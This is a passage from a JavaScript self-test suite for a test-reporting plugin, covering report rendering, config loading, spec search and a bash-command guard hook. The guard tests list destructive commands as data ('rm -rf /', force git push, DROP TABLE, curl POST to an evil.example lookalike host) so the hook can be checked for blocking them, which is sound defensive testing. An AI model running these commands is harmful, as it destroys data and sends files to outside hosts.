  const dup = readFileSync(path.join(T, "ev/report3/index.html"), "utf8");
  check("test detail shows stack and file", /playwright · b\.spec\.ts/.test(dup));
  const longFile = w("ev/long.json", JSON.stringify(mk([cs("L")], [tt("[L] long", ["L"], { status: "failed", error: Array.from({ length: 12 }, (_, i) => `line ${i + 1}`).join("\n") })])));
  run("core/render-html.mjs", [longFile, "--out", path.join(T, "ev/report4")]);
  const lg = readFileSync(path.join(T, "ev/report4/index.html"), "utf8");
  check("C: a long error shows 6 lines, the rest folded", /line 6\n?<\/div><details class="more"><summary>xem thêm \(6 dòng\)<\/summary>/.test(lg) && !/line 7[\s\S]*?<details class="more">/.test(lg.slice(0, lg.indexOf('details class="more"'))), lg.slice(lg.indexOf("line 1"), lg.indexOf("line 1") + 300));
  check("failed test: error calls listed, the full call list folded", /<div class="err">GET \/a → 500<\/div><details class="calls"><summary>1 call\(s\)/.test(dup), dup.slice(dup.indexOf("GET /a"), dup.indexOf("GET /a") + 200));
  check("report header: logo, title and menu in one top bar", /<header class="topbar"><div class="brandrow">[\s\S]*?<\/div><nav>(?=[\s\S]*href="#overview")(?=[\s\S]*href="#appendix")[\s\S]*?<\/nav><\/header>/.test(dup) && (dup.match(/class="brandrow"/g) || []).length === 1, dup.slice(dup.indexOf("<body>"), dup.indexOf("<body>") + 600));
  const eaFile = w("ev/ea.json", JSON.stringify(mk([cs("E")], [tt("[E] grid", ["E"], { status: "failed", error: "rows: grid rows expected 625[a] got 626[b]" })])));
  run("core/render-html.mjs", [eaFile, "--out", path.join(T, "ev/report5")]);
  const eah = readFileSync(path.join(T, "ev/report5/index.html"), "utf8");
  check("failed test: Expected and Actual in labelled columns, raw error folded", /<table class="ea"><thead><tr><th><\/th><th>Expected<\/th><th>Actual<\/th><\/tr><\/thead><tbody><tr><td class="lbl">rows: grid rows<\/td><td class="exp">625\[a\]<\/td><td class="act">626\[b\]<\/td><\/tr>/.test(eah) && /<details class="raw"><summary>Lỗi gốc<\/summary>/.test(eah), eah.slice(eah.indexOf('class="ea"'), eah.indexOf('class="ea"') + 400));
  check("Cần xử lý: failed cases in a table with Expected / Actual", /<table class="att">[\s\S]*?<a href="#c-E">[\s\S]*?625\[a\][\s\S]*?626\[b\]/.test(eah.slice(eah.indexOf('id="attention"'), eah.indexOf('id="cases"'))));
  const manyFile = w("ev/many.json", JSON.stringify(mk([cs("M")], [tt("[M] two shots", ["M"], { shots: [shotPath, shotPath] })])));
  run("core/render-html.mjs", [manyFile, "--out", path.join(T, "ev/report6")]);
  check("test with several shots: a gallery under the text, not one shot per line", /<div class="test-body many-shots"><div class="test-main">/.test(readFileSync(path.join(T, "ev/report6/index.html"), "utf8")));
  check("test with a shot: error left, shot right", /<div class="test-body has-shots"><div class="test-main">[\s\S]*?<\/div><div class="test-ev"><div class="shots">/.test(ev), ev.slice(ev.indexOf("test-body"), ev.indexOf("test-body") + 300));
  check("links into a closed fold open it", /hashchange/.test(dup));
  const emptyFile = w("ev/empty.json", JSON.stringify(mk([], [])));
  run("core/render-html.mjs", [emptyFile, "--out", path.join(T, "ev/report2")]);
  check("empty run is INCOMPLETE, never PASS", /verdict-incomplete/.test(readFileSync(path.join(T, "ev/report2/index.html"), "utf8")));
}

// Design & code block of a failed case (core/report-design.mjs): crop of the frame image + file:line list
section("render-html design block");
{
  // valid PNG (white, blue rect at 2x of the node box) built here: no binary in the repo
  const crc = (buf) => { let c = ~0; for (const b of buf) { c ^= b; for (let k = 0; k < 8; k++) c = c & 1 ? (c >>> 1) ^ 0xedb88320 : c >>> 1; } return ~c >>> 0; };
  const chunk = (type, data) => { const t = Buffer.concat([Buffer.from(type), data]); const o = Buffer.alloc(8 + data.length + 4); o.writeUInt32BE(data.length, 0); t.copy(o, 4); o.writeUInt32BE(crc(t), 8 + data.length); return o; };
  const pw = 780, ph = 1600, row = 1 + pw * 3, raw = Buffer.alloc(row * ph, 255);
  for (let y = 0; y < ph; y++) { raw[y * row] = 0; for (let x = 0; x < pw; x++) { const blue = x >= 80 && x < 680 && y >= 1000 && y < 1100; if (blue) { raw[y * row + 1 + x * 3] = 30; raw[y * row + 2 + x * 3] = 90; } } }
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(pw, 0); ihdr.writeUInt32BE(ph, 4); ihdr[8] = 8; ihdr[9] = 2;
  const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk("IHDR", ihdr), chunk("IDAT", deflateSync(raw)), chunk("IEND", Buffer.alloc(0))]);
  mkdirSync(path.join(T, "dg/out"), { recursive: true });
  mkdirSync(path.join(T, "dg/design"), { recursive: true });
  writeFileSync(path.join(T, "dg/design/AUTH-01-M.png"), png);
  writeFileSync(path.join(T, "dg/design/bad.png"), "not a png at all, just text bytes");
  const base = readJson(path.join(T, "W/results.json"));
  const mk = (design) => ({ ...base, cases: base.cases.map((c) => (c.id === "F-001" ? { ...c, design } : c)) });
  const ent = (id, box, extra = {}) => ({ id, frame: "AUTH-01-M", size: { w: 390, h: 800 }, box, image: "../design/AUTH-01-M.png", ...extra });
  const full = { frame: "AUTH-01-M", ids: [ent("AUTH-01-M-AU-06", { x: 40, y: 500, w: 300, h: 50 }), ent("AUTH-01-M-AU-07", { x: 40, y: 500, w: 300, h: 50 })],
    code: { "AUTH-01-M-AU-06": { refs: [{ file: "src/a.vue", line: 3 }], more: 2 }, "AUTH-01-M-AU-07": { refs: [], more: 0 }, "<ONLY-CODE>": { refs: [{ file: "src/<b>.vue", line: 9 }], more: 0 } } };
  const render = (name, design) => {
    const rf = path.join(T, "dg/out", `${name}.json`); writeFileSync(rf, JSON.stringify(mk(design)));
    const o = path.join(T, "dg/out", name);
    const r = run("core/render-html.mjs", [rf, "--out", o]);
    return { r, html: existsSync(path.join(o, "index.html")) ? readFileSync(path.join(o, "index.html"), "utf8") : "" };
  };
  const a = render("full", full);
  const n = (re, s) => (s.match(re) || []).length;
  check("design block: title, IDs, file:line, +k more", a.html.includes("Design &amp; code") && a.html.includes("AUTH-01-M-AU-06") && a.html.includes("src/a.vue:3") && /\+2 more/.test(a.html), a.r.all);
  check("design block: one PNG data URI for two IDs of one frame", n(/data:image\/png;base64,/g, a.html) === 1, String(n(/data:image\/png;base64,/g, a.html)));
  check("design block: texts escaped, code-only ID still listed", a.html.includes("src/&lt;b&gt;.vue:9") && !a.html.includes("src/<b>.vue"), "");
  // scale 2 (780/390): background-size = frame width in px, offset = -box x/y
  check("design block: crop positioned from box and size.w, red outline, square", /class="dcrop fr-0" style="width:324px;height:74px;background-size:390px auto;background-position:-28px -488px"/.test(a.html), a.html.slice(a.html.indexOf("class=\"dcrop") - 100, a.html.indexOf("class=\"dcrop") + 400));
  const out = render("outside", { ...full, ids: [ent("AUTH-01-M-AU-06", { x: 500, y: 900, w: 30, h: 30 })] });
  check("design block: box outside the frame → no crop, no negative size, block kept", out.r.code === 1 && out.html.includes("src/a.vue:3") && !out.html.includes('class="dcrop') && !/-\d+(\.\d+)?px;height/.test(out.html), out.r.all);
  for (const [name, d] of [["null", { ...full, ids: full.ids.map((e) => ({ ...e, image: null })) }], ["missing", { ...full, ids: full.ids.map((e) => ({ ...e, image: "../design/none.png" })) }], ["bad", { ...full, ids: full.ids.map((e) => ({ ...e, image: "../design/bad.png" })) }], ["nosize", { ...full, ids: full.ids.map((e) => ({ ...e, size: undefined })) }]]) {
    const b = render(name, d);
    check(`design block, image ${name}: block present, no crop, no crash`, b.r.code === 1 && b.html.includes("Design &amp; code") && b.html.includes("src/a.vue:3") && !b.html.includes("data:image/png") && !b.html.includes('class="dcrop'), b.r.all);
  }
  const none = render("nodesign", undefined);
  check("no design → no block", none.r.code === 1 && !none.html.includes("Design &amp; code"), none.r.all);
}

// ── cleanup-list ──────────────────────────────────────────────────────────────
section("cleanup-list");
{
  const data = path.join(T, "W/data-created.md");
  let r = run("core/cleanup-list.mjs", [data]);
  check("records left → exit 1", r.code === 1 && /1 left \(UI\), 1 needs-be, 1 done/.test(r.out), r.all);
  writeFileSync(data, readFileSync(data, "utf8").replace("| left |", "| deleted |").replace("| needs-be |", "| reverted |"));
  r = run("core/cleanup-list.mjs", [data]);
  check("all cleaned → exit 0", r.code === 0, r.all);
  r = run("core/cleanup-list.mjs", [path.join(T, "nope.md")]);
  check("missing file → exit 2", r.code === 2);
}

// ── init ──────────────────────────────────────────────────────────────────────
section("init");
{
  const repo = path.join(T, "repo");
  mkdirSync(repo, { recursive: true });
  writeFileSync(path.join(repo, ".gitignore"), "node_modules/\ntest-work/_out/");
  writeFileSync(path.join(repo, "package.json"), JSON.stringify({ devDependencies: { jest: "1" } }));
  let r = run("core/init.mjs", [repo]);
  check("first run creates config + work dir", r.code === 0 && existsSync(path.join(repo, "test.config.json")) && existsSync(path.join(repo, "test-work")), r.all);
  check("detects jest", /detected stacks: jest/.test(r.out), r.out);
  const chk = run("core/config.mjs", ["--check"], { cwd: repo });
  check("fresh template: ${NAME} inside $comment is not asked for", !/\bNAME\b/.test(chk.out.replace(/NAME=/g, "")) && /DESIGN_SPECS/.test(chk.out), chk.out);
  const gi1 = readFileSync(path.join(repo, ".gitignore"), "utf8");
  check(".gitignore keeps existing lines, no duplicate", gi1.startsWith("node_modules/\ntest-work/_out/\n") && gi1.split(/\r?\n/).filter((l) => l === "test-work/_out/").length === 1 && gi1.includes("test-work/_spec/"), gi1);
  writeFileSync(path.join(repo, "test.config.json"), JSON.stringify({ project: "mine" }));
  r = run("core/init.mjs", [repo]);
  check("second run: .gitignore unchanged", readFileSync(path.join(repo, ".gitignore"), "utf8") === gi1 && /entries present/.test(r.out), r.all);
  check("second run: config not overwritten", readJson(path.join(repo, "test.config.json")).project === "mine" && /exists, kept/.test(r.out), r.all);
  check("init: local file gitignored + created", gi1.split(/\r?\n/).includes("test.config.local.json") && existsSync(path.join(repo, "test.config.local.json")), gi1);
}

// ── config (shared + per-machine local file) ──────────────────────────────────
section("config");
{
  const C = path.join(T, "cfg");
  mkdirSync(path.join(C, "specs"), { recursive: true });
  w("cfg/specs/SCR001 a.xlsx", "x");
  const shared = {
    vars: { DESIGN_SPECS: "Design spec folder", BACKEND_REPO: "Backend repo folder" },
    specPaths: [{ path: "${DESIGN_SPECS}", kind: "design" }],
    stacks: [{ id: "be", dir: "${BACKEND_REPO}" }],
    environments: { local: { baseUrl: "http://localhost:3000", writable: true }, test: { baseUrl: "https://t.example", writable: false } },
  };
  const cf = j("cfg/test.config.json", shared);
  const env = { DESIGN_SPECS: "", BACKEND_REPO: "" };
  let r = run("core/config.mjs", ["--config", cf, "--check"], { env });
  check("no local file → exit 1, lists every name with its description", r.code === 1 && /DESIGN_SPECS — Design spec folder/.test(r.out) && /BACKEND_REPO — Backend repo folder/.test(r.out), r.all);
  r = run("core/find-spec.mjs", ["SCR001", "--config", cf], { env });
  check("find-spec stops when a value is missing (exit 2, names it)", r.code === 2 && /DESIGN_SPECS/.test(r.err), r.all);
  r = run("core/config.mjs", ["--config", cf, "--set", `DESIGN_SPECS=${path.join(C, "specs")}`], { env });
  check("--set creates the local file", r.code === 0 && readJson(path.join(C, "test.config.local.json")).vars.DESIGN_SPECS === path.join(C, "specs"), r.all);
  r = run("core/config.mjs", ["--config", cf, "--check"], { env });
  check("only the still-missing name is asked", r.code === 1 && /BACKEND_REPO/.test(r.out) && !/DESIGN_SPECS/.test(r.out), r.all);
  run("core/config.mjs", ["--config", cf, "--set", "BACKEND_REPO=./nope-backend"], { env });
  r = run("core/config.mjs", ["--config", cf, "--check"], { env });
  check("value set but folder missing → reported", r.code === 1 && /folder does not exist[\s\S]*BACKEND_REPO = \.\/nope-backend/.test(r.out), r.all);
  mkdirSync(path.join(C, "nope-backend"));
  r = run("core/config.mjs", ["--config", cf, "--check"], { env });
  check("all set → exit 0", r.code === 0 && /config ok: 2 var/.test(r.out), r.all);
  r = run("core/find-spec.mjs", ["SCR001", "--config", cf, "--json"], { env });
  check("find-spec uses the local path", r.code === 0 && /SCR001 a\.xlsx/.test(r.out), r.all);
  r = run("core/config.mjs", ["--config", cf, "--check"], { env: { DESIGN_SPECS: path.join(C, "nope-env"), BACKEND_REPO: "" } });
  check("environment variable wins over the local file", r.code === 1 && /DESIGN_SPECS = .*nope-env/.test(r.out), r.all);
  // local overrides: objects merge, values replace
  const loc = readJson(path.join(C, "test.config.local.json"));
  j("cfg/test.config.local.json", { ...loc, environments: { local: { baseUrl: "http://localhost:3001" } } });
  r = run("core/config.mjs", ["--config", cf, "--print"], { env });
  let p = {};
  try { p = JSON.parse(r.out); } catch { /* reported below */ }
  check("--print: local override merged (baseUrl replaced, writable kept, other env kept)",
    p.environments?.local?.baseUrl === "http://localhost:3001" && p.environments.local.writable === true && p.environments.test?.baseUrl === "https://t.example" && !("vars" in p), r.all);
  check("--print: ${VAR} resolved", p.specPaths?.[0]?.path === path.join(C, "specs"), JSON.stringify(p.specPaths));
  const { loadEnvironments } = await import(pathToFileURL(path.join(PLUGIN, "kit/env.mjs")).href);
  const envs = loadEnvironments(cf);
  check("kit environments see the local override", envs.find((e) => e.name === "local")?.match === "http://localhost:3001", JSON.stringify(envs));
  const { loadConfig } = await import(pathToFileURL(path.join(PLUGIN, "core/config.mjs")).href);
  j("cfg/home.json", { vars: { H: "" }, specPaths: ["${H}/specs", "~/x"] });
  j("cfg/home.local.json", { vars: { H: "~/proj" } });
  const hc = loadConfig(path.join(C, "home.json"), { env: {} });
  check("~ expands to the home folder", hc.specPaths[0] === `${path.join(os.homedir(), "proj")}/specs` && hc.specPaths[1] === path.join(os.homedir(), "x"), JSON.stringify(hc.specPaths));
  const git = (args) => spawnSync("git", args, { cwd: C, encoding: "utf8" });
  if (git(["init", "-q"]).status === 0) {
    r = run("core/config.mjs", ["--config", cf, "--check"], { env });
    check("git: local file not ignored → warning", /not in \.gitignore/.test(r.out), r.all);
    git(["add", "-f", "test.config.local.json"]);
    r = run("core/config.mjs", ["--config", cf, "--check"], { env });
    check("git: local file committed → exit 1 with git rm --cached", r.code === 1 && /git rm --cached test\.config\.local\.json/.test(r.out), r.all);
  } else check("git available for the tracked-file check", false, "git init failed");
}

// ── find-spec ─────────────────────────────────────────────────────────────────
section("find-spec");
{
  const S = path.join(T, "fs");
  const touch = (rel, d) => {
    const f = w(path.join("fs", rel), "x");
    return f;
  };
  touch("docs/SCR001 overview.md");
  touch("docs/unrelated.md");
  touch("shared/design/SCR001 search screen.xlsx");
  touch("shared/design/api-SCR001-list.xlsx");
  touch("shared/design/api-OTHER-list.xlsx");
  touch("shared/design/~$SCR001 search screen.xlsx");
  touch("shared/design/SCR001/notes.md");
  touch("acc/Sample Screen acceptance.xlsx");
  touch("dec/SCR001-decisions.md");
  const cfg = {
    specPaths: [
      "docs",
      { path: path.join(S, "shared/design"), kind: "screen", match: ["{scope} *", "api-{scope}-*"], exclude: ["~$*"], kinds: { "api-*": "api" } },
      { path: "acc", kind: "acceptance", match: ["*{scope}*.xls*"] },
      { path: "dec", kind: "decision" },
      { path: "missing-folder", kind: "x" },
    ],
    scopes: { SCR001: ["Sample Screen"] },
    specPrecedence: ["decision", "api", "screen", "acceptance"],
  };
  writeFileSync(path.join(S, "test.config.json"), JSON.stringify(cfg));
  const r = run("core/find-spec.mjs", ["SCR001", "--config", path.join(S, "test.config.json"), "--json"]);
  check("exit 0 with hits", r.code === 0, r.all);
  let hits = [];
  try {
    hits = JSON.parse(r.out).hits;
  } catch {
    /* reported below */
  }
  const names = hits.map((h) => path.basename(h.path));
  const kindOf = (n) => hits.find((h) => path.basename(h.path) === n)?.kind;
  check("string entry → kind doc, match by scope", kindOf("SCR001 overview.md") === "doc" && !names.includes("unrelated.md"), names);
  check("object entry match + exclude", names.includes("SCR001 search screen.xlsx") && !names.some((n) => n.startsWith("~$")) && !names.includes("api-OTHER-list.xlsx"), names);
  check("folder named by scope is a hit", names.includes("notes.md"), names);
  check("`kinds`: screen file keeps entry kind", kindOf("SCR001 search screen.xlsx") === "screen", JSON.stringify(hits));
  check("`kinds`: api-* file gets kind api", kindOf("api-SCR001-list.xlsx") === "api", JSON.stringify(hits));
  check("`scopes` alias finds the feature name", kindOf("Sample Screen acceptance.xlsx") === "acceptance", names);
  const order = [...new Set(hits.map((h) => h.kind))];
  check("`specPrecedence` order", JSON.stringify(order) === JSON.stringify(["decision", "api", "screen", "acceptance", "doc"]), order);
  check("missing specPaths folder reported", /specPaths not found: .*missing-folder/.test(r.err), r.err);
  const r2 = run("core/find-spec.mjs", ["NOPE999", "--config", path.join(S, "test.config.json")]);
  check("no hits → exit 1", r2.code === 1, r2.all);
  const r3 = run("core/find-spec.mjs", ["SCR001", "--config", path.join(S, "none.json")]);
  check("missing config → exit 2", r3.code === 2);
  // path excludes + scopeMatch: one shared folder split by screen family
  for (const f of ["specs/web-api/api-W01-list.xlsx", "specs/mobile/api-W01-list.xlsx", "specs/mobile/api-A01-list.xlsx", "specs/web-api/api-A01-list.xlsx",
    "specs/web-legacy/A01 x.xlsx", "specs/archive/API/api-W01-list.xlsx", "specs/web-api/old/api-W01-list.xlsx"]) touch(f);
  const fn = path.join(S, "specs");
  writeFileSync(path.join(S, "sm.json"), JSON.stringify({
    scopes: { WEB01: ["W01"], APP01: ["A01"] },
    specPaths: [
      { path: fn, kind: "api", match: ["api-{scope}-*", "{scope} *"], exclude: ["mobile/**", "**/archive/**", "**/old/**"], scopeMatch: ["WEB*"] },
      { path: fn, kind: "api", match: ["api-{scope}-*", "{scope} *"], exclude: ["web-api/**", "web-legacy/**", "**/archive/**"], scopeMatch: ["APP*"] },
    ],
  }));
  const rel = (o) => { try { return JSON.parse(o).hits.map((h) => path.relative(fn, h.path).split(path.sep).join("/")).sort(); } catch { return []; } };
  const pc = rel(run("core/find-spec.mjs", ["WEB01", "--config", path.join(S, "sm.json"), "--json"]).out);
  check("exclude with / matches the relative path; scopeMatch picks the WEB entry", JSON.stringify(pc) === JSON.stringify(["web-api/api-W01-list.xlsx"]), pc);
  const mb = rel(run("core/find-spec.mjs", ["APP01", "--config", path.join(S, "sm.json"), "--json"]).out);
  check("scopeMatch picks the APP entry (web-api/** and web-legacy/** excluded)", JSON.stringify(mb) === JSON.stringify(["mobile/api-A01-list.xlsx"]), mb);
}

// ── scan-specs ────────────────────────────────────────────────────────────────
section("scan-specs");
{
  for (const s of ["S001", "S002", "S003"]) w(`sc/画面設計/${s}/design.xlsx`, "x");
  w("sc/API/list.xlsx", "x");
  w("sc/受入/at.xlsx", "x");
  w("sc/node_modules/x/readme.md", "x");
  const r = run("core/scan-specs.mjs", [path.join(T, "sc"), "--json"]);
  let out = [];
  try {
    out = JSON.parse(r.out);
  } catch {
    /* reported below */
  }
  const by = (k) => out.filter((f) => f.kind === k);
  check("kinds api / acceptance / screen found", by("api").length === 1 && by("acceptance").length === 1 && by("screen").length === 1, r.out);
  check("3 sibling folders roll up to the parent", by("screen")[0]?.folder.endsWith("画面設計") && by("screen")[0]?.subfolders === 3 && by("screen")[0]?.docs === 3, JSON.stringify(by("screen")));
  check("node_modules skipped", !out.some((f) => f.folder.includes("node_modules")));
  const r2 = run("core/scan-specs.mjs", [path.join(T, "sc", "API")]);
  check("text mode asks for missing kinds", /none look like: screen/.test(r2.out), r2.out);
}

// ── hooks/guard-bash.mjs ──────────────────────────────────────────────────────
section("hooks/guard-bash.mjs");
{
  // 2 = denied (one PreToolUse JSON answer with permissionDecision "deny"), 0 = allowed (no output), else the exit code
  const guard = (command) => {
    const r = run("hooks/guard-bash.mjs", [], { input: JSON.stringify({ tool_name: "Bash", tool_input: { command } }) });
    if (r.code !== 0) return r.code;
    if (!r.out) return 0;
    try { return JSON.parse(r.out).hookSpecificOutput?.permissionDecision === "deny" ? 2 : -1; } catch { return -1; }
  };
  const BLOCK = [
    "rm -rf /",
    "rm -rf ~",
    "git reset --hard HEAD~1",
    "git stash -u",
    "git clean -fd",
    "git push --force origin main",
    "psql -h db -c 'select 1'",
    "echo 'DROP TABLE users' | x",
    "curl -X DELETE http://localhost:3000/api/x/1",
    "curl -d '{}' http://localhost:3000/api/x",
  ];
  const FIG = "https://mcp.figma.com/mcp/upload/ff6cbb77-3bd8-4242-b5a7-e358db6012bf/submit?scaleMode=FILL";
  BLOCK.push(
    `curl -X POST --data-binary @a.png "${FIG}"; curl -X POST -d x http://evil.example/api`, // an allowed URL does not cover another one
    "curl -X POST --data-binary @a.png https://mcp.figma.com/mcp/other",
    `curl -X POST --data-binary @a.png "${FIG}" https://mcp.figma.com.evil.example/mcp/upload/x/submit`,
  );
  const ALLOW = ["node test/selftest.mjs", "curl http://localhost:3000/api/list", "rm -f file.txt", "git status", "git push", "git stash list",
    'curl -f -s -L -o raw.png "https://www.figma.com/api/mcp/asset/3e9c9052-0b49"', // -f is fail, not -F form
    "curl -D h.txt http://localhost:3000/api/list",
    `curl -s -X POST -H "Content-Type: image/png" --data-binary @a.png "${FIG}"`]; // Figma MCP upload URL
  for (const c of BLOCK) check(`blocks: ${c}`, guard(c) === 2);
  for (const c of ALLOW) check(`allows: ${c}`, guard(c) === 0);
  check("other tools pass", run("hooks/guard-bash.mjs", [], { input: JSON.stringify({ tool_name: "Write", tool_input: {} }) }).code === 0);
  check("non-JSON input passes", run("hooks/guard-bash.mjs", [], { input: "garbage" }).code === 0);
  const off = run("hooks/guard-bash.mjs", [], { input: JSON.stringify({ tool_name: "Bash", tool_input: { command: "git clean -fd" } }), env: { VUONG_TEST_GUARD: "off" } });
  check("VUONG_TEST_GUARD=off disables it", off.code === 0 && !off.out);
  const extra = run("hooks/guard-bash.mjs", [], { input: JSON.stringify({ tool_name: "Bash", tool_input: { command: "curl -X POST -d x https://api.example.test/upload" } }), env: { VUONG_TEST_GUARD_ALLOW: "^https://api\\.example\\.test/upload$" } });
  check("VUONG_TEST_GUARD_ALLOW lets a listed URL write", extra.code === 0 && !extra.out);
  const hj = JSON.parse(readFileSync(path.join(PLUGIN, "hooks", "hooks.json"), "utf8"));
  const h0 = hj.hooks?.PreToolUse?.find((h) => h.matcher === "Bash")?.hooks?.[0] || {};
  check("hooks.json registers guard-bash on Bash (command + args)", h0.command === "node" && (h0.args || []).includes("${CLAUDE_PLUGIN_ROOT}/hooks/guard-bash.mjs"), JSON.stringify(h0));
}

// ── parsers backward compat ───────────────────────────────────────────────────
section("parsers backward compat");
{
  const old = w(
    "old/cases.md",
    [
      "# Cases — old",
      "- Inventory: inventory.md (commit 123)",
      "- Approved by: Tester   ·   Date: 2026-01-01",
      "",
      table(CASE_HEAD, [["A-001", "ut", "I1", "s", "1", "SRS", "none: pure", "N"]]),
      "",
      table(["Inventory ref", "Reason"], [["I9", "out of scope"]]),
      "",
    ].join("\n")
  );
  const { parseCases, tagsOf } = await import(pathToFileURL(path.join(PLUGIN, "core/parsers.mjs")).href);
  const p = parseCases(old);
  check('"Inventory:" header read as flows', p.flows.startsWith("inventory.md"), p.flows);
  check('"Inventory ref" table read as not covered', p.notCovered[0]?.ref === "I9" && p.notCovered[0]?.reason === "out of scope", JSON.stringify(p.notCovered));
  check("tagsOf: several tags, spaces inside", JSON.stringify(tagsOf("[A-1] and [QA 1.2] x")) === JSON.stringify(["A-1", "QA 1.2"]));
}

// ── code-ref + collect design block ──────────────────────────────────────────
section("code-ref");
{
  const { codeRefs } = await import(pathToFileURL(path.join(PLUGIN, "core/code-ref.mjs")).href);
  const ID = "AUTH-01-M-AU-06";
  w("cr/src/a.vue", `<template>\n<div>\n<button data-vd-id="${ID}">Go</button>\n</div></template>`);
  w("cr/src/node_modules/x.js", `h("b", { "data-vd-id": "${ID}" })`);
  w("cr/src/deep/dist/y.js", `<b data-vd-id="${ID}">`);
  w("cr/src/b.tsx", `const a = <i data-vd-id={'AUTH-01-M-X.1'} />; const o = { "data-vd-id": "${ID}" };`);
  w("cr/src/notes.txt", `data-vd-id="${ID}"`);
  const root = path.join(T, "cr");
  let m = codeRefs([ID, "AUTH-01-M-X.1", "NOPE"], [path.join(root, "src")], { base: root });
  check("code-ref finds every line, skips node_modules / dist / other extensions", m.get(ID).refs.map((r) => `${r.file}:${r.line}`).join() === "src/a.vue:3,src/b.tsx:1", JSON.stringify(m.get(ID)));
  check("code-ref: attr={'ID'} form and escaped regex chars (.)", m.get("AUTH-01-M-X.1").refs.length === 1 && m.get("NOPE").refs.length === 0);
  check("code-ref: missing root is skipped", codeRefs([ID], [path.join(root, "none")], { base: root }).get(ID).refs.length === 0);
  w("cr7/src/l.js", Array.from({ length: 7 }, () => `<i data-vd-id="${ID}">`).join("\n"));
  m = codeRefs([ID], [path.join(T, "cr7/src")], { base: path.join(T, "cr7") });
  check("code-ref caps at 5 and counts the rest", m.get(ID).refs.length === 5 && m.get(ID).more === 2, JSON.stringify(m.get(ID)));
  m = codeRefs([ID], [path.join(root, "src")], { attr: "data-x", base: root });
  check("code-ref: custom attr", m.get(ID).refs.length === 0);

  // collect: a failed case gets design + code, a passed case does not
  const mk = (id, ui) => [id, "e2e", "E1", "go", "ok", "SRS 1", "none: pure function", "N", ui];
  w("cc/test.config.json", JSON.stringify({ ui: { idAttr: "data-vd-id", sourceDirs: ["src", "missing"] } }));
  w("cc/src/a.vue", `<template>\n<button data-vd-id="${ID}">Go</button>\n</template>`);
  w("cc/src/b.vue", `<i data-vd-id="FROM-KIT-1"></i>`);
  j("cc/design/design-data.json", { screens: [{ code: "AUTH-01-M", scr: "S1", size: { w: 390, h: 844 }, image: "AUTH-01-M.png", nodes: [{ id: ID, kind: "button", box: { x: 1, y: 2, w: 3, h: 4 } }] }, { code: "AUTH-02-M", size: { w: 10, h: 20 }, nodes: [] }] });
  w("cc/design/AUTH-01-M.png", "png");
  const head = casesMd([]).replace(/\|.*\n\|.*\n/, "");
  w("cc/W/cases.md", head + table([...CASE_HEAD, "UI"], [mk("TC-AUTH-01-M-01", ID), mk("TC-AUTH-01-M-02", "AUTH-01-M"), mk("TC-AUTH-01-M-03", ID), mk("TC-PRICING-01", "—"), mk("TC-AUTH-02-M-UI", "AUTH-02-M")]) + "\n");
  const bad = (n, extra = {}) => ({ file: "e.mjs", name: `[${n}] t`, ids: [n], status: "failed", error: "x", shots: [], ...extra });
  j("cc/W/e2e/e2e-results.json", { tests: [bad("TC-AUTH-01-M-01"), bad("TC-AUTH-01-M-02", { uiIds: ["FROM-KIT-1"] }), { ...bad("TC-AUTH-01-M-03"), status: "passed" }, bad("TC-PRICING-01"), bad("TC-AUTH-02-M-UI")] });
  const outR = path.join(T, "cc/W/out/results.json");
  const r = run("core/collect.mjs", ["--cases", path.join(T, "cc/W/cases.md"), "--out", outR, "--e2e-dir", path.join(T, "cc/W/e2e"), "--root", path.join(T, "cc")]);
  check("collect (design block) exits 0", r.code === 0, r.all);
  const R = existsSync(outR) ? readJson(outR) : { cases: [] };
  const cs = (id) => R.cases.find((c) => c.id === id) || {};
  const d1 = cs("TC-AUTH-01-M-01").design || {};
  check("collect: failed case gets design + code", d1.code?.[ID]?.refs.length === 1 && d1.code[ID].refs[0].file === "src/a.vue" && d1.code[ID].refs[0].line === 2, JSON.stringify(d1));
  check("collect: design.frame from anchor; ids[] frame/box/image (relative to results.json)", d1.frame === "AUTH-01-M" && d1.ids?.[0]?.id === ID && d1.ids[0].box.w === 3 && d1.ids[0].size?.w === 390 && d1.ids[0].size?.h === 844 && d1.ids[0].image === "../../design/AUTH-01-M.png", JSON.stringify(d1));
  const d2 = cs("TC-AUTH-01-M-02").design || {};
  check("collect: frame code in UI column → frame entry with screen size; kit uiIds searched", d2.ids?.[0]?.box?.w === 390 && d2.code?.["FROM-KIT-1"]?.refs[0].file === "src/b.vue", JSON.stringify(d2));
  check("collect: image null when the file is missing", cs("TC-AUTH-02-M-UI").design?.ids?.[0]?.image === null, JSON.stringify(cs("TC-AUTH-02-M-UI").design));
  check("collect: passed case has no design block", !("design" in cs("TC-AUTH-01-M-03")));
  check("collect: failed case with no ID has no design block", !("design" in cs("TC-PRICING-01")));

  // ui.sourceDirs default: src when the repo has it, else the repo root
  w("ns/test.config.json", "{}");
  w("ns/app/views/a.vue", `<template>\n<button data-vd-id="${ID}">Go</button>\n</template>`);
  j("ns/design/design-data.json", { screens: [{ code: "AUTH-01-M", size: { w: 390, h: 844 }, nodes: [{ id: ID, kind: "button", box: { x: 1, y: 2, w: 3, h: 4 } }] }] });
  w("ns/W/cases.md", head + table([...CASE_HEAD, "UI"], [mk("TC-AUTH-01-M-01", ID)]) + "\n");
  j("ns/W/e2e/e2e-results.json", { tests: [bad("TC-AUTH-01-M-01")] });
  const outNs = path.join(T, "ns/W/out/results.json");
  const rn = run("core/collect.mjs", ["--cases", path.join(T, "ns/W/cases.md"), "--out", outNs, "--e2e-dir", path.join(T, "ns/W/e2e"), "--root", path.join(T, "ns")]);
  const refNs = rn.code === 0 ? readJson(outNs).cases[0].design?.code?.[ID]?.refs?.[0] : null;
  check("collect: no src/ in the repo → ID found under another folder (default = repo root)", refNs?.file === "app/views/a.vue" && refNs.line === 2, rn.all + JSON.stringify(refNs));
  // non-array screens / nodes in design-data must not break collect or the index
  const { designIndex } = await import(pathToFileURL(path.join(PLUGIN, "core/design-data.mjs")).href);
  check("designIndex: non-array screens / nodes → empty, no throw", designIndex({ screens: "x" }).frames.size === 0 && designIndex({ screens: [{ code: "A", nodes: {} }] }).ids.size === 0 && designIndex({ screens: [{ code: "A", nodes: {} }] }).frames.has("A") && designIndex(null).frames.size === 0);
}

// ── kit/e2e-kit.mjs (optional, needs Playwright) ─────────────────────────────
section("kit/e2e-kit.mjs");
{
  const from = process.env.VT_PLAYWRIGHT_FROM;
  let resolvable = false;
  if (from) {
    try {
      createRequire(path.join(path.resolve(from), "noop.js")).resolve("playwright");
      resolvable = true;
    } catch {
